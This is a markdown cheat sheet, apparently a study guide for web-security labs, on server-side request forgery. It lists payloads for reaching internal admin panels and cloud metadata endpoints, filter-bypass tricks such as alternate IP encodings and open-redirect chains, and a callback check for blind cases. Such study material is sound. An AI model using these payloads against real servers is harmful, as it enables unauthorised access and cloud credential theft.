# Server-Side Request Forgery (SSRF)

[← Back to index](../README.md) · Stage 2/3 (reach internal services)

When the server fetches a URL you control, you can point it at internal services it trusts — admin panels, cloud metadata, or Collaborator for blind confirmation.

> **The one rule:** Confirm the fetch reaches *somewhere* first (a Collaborator ping proves SSRF even when every internal address is filtered) → then refine the target and defeat the filter.

## Decision tree

```mermaid
flowchart TD
  A["Server fetches a URL you supply?"] --> B{"Response shown back?"}
  B -->|yes| C["Point at internal service"]
  B -->|no| BL["Blind: confirm via Collaborator"]
  C --> D{"Filtered?"}
  D -->|no| HIT["localhost/admin, 169.254.169.254"]
  D -->|allowlist| AL["@ / # / subdomain tricks"]
  D -->|blocklist| BLK["decimal IP / 127.1 / redirect"]
  HIT --> OUT["Use internal response"]
  AL --> OUT
  BLK --> OUT
  BL --> OUT
```

## 1. Find the fetcher

A parameter holding a URL/hostname: stock check against another store, webhook, link preview, image-from-URL, PDF renderer, proxying API.

## 2. Targets

```text
http://localhost/admin                              # internal admin
http://localhost/admin/delete?username=carlos
http://169.254.169.254/latest/meta-data/            # cloud metadata
```

## 3. Filter bypass

```text
# allowlist (must contain a trusted host)
https://trusted.com@localhost/admin
https://localhost#trusted.com/admin
# blocklist (blocks localhost/127.0.0.1)
http://127.1/     http://2130706433/     http://[::1]/     http://0177.0.0.1/
# open-redirect chain — the filter only sees the allowed URL
https://TARGET/product/next?path=http://169.254.169.254/
```

## 4. Blind SSRF

```text
https://ID.COLLAB      # DNS+HTTP hit = SSRF confirmed; then sweep internal hosts/ports
```

## Troubleshooting

- **No Collaborator hit at all** → the parameter may not be fetched server-side; re-confirm the sink.
- **Allowlist** → `@`, `#`, or a redirect so the trusted host appears but resolves internal.
- **Blocklist** → alternate IP encodings (decimal, octal, `127.1`, `[::1]`).
- **Fetched but no body** → blind; pivot to an open redirect or infer from differences.
- **Goal is the file** → SSRF reaches *services*; to read `/home/carlos/secret` you usually chain to an internal admin action, not a direct file read.
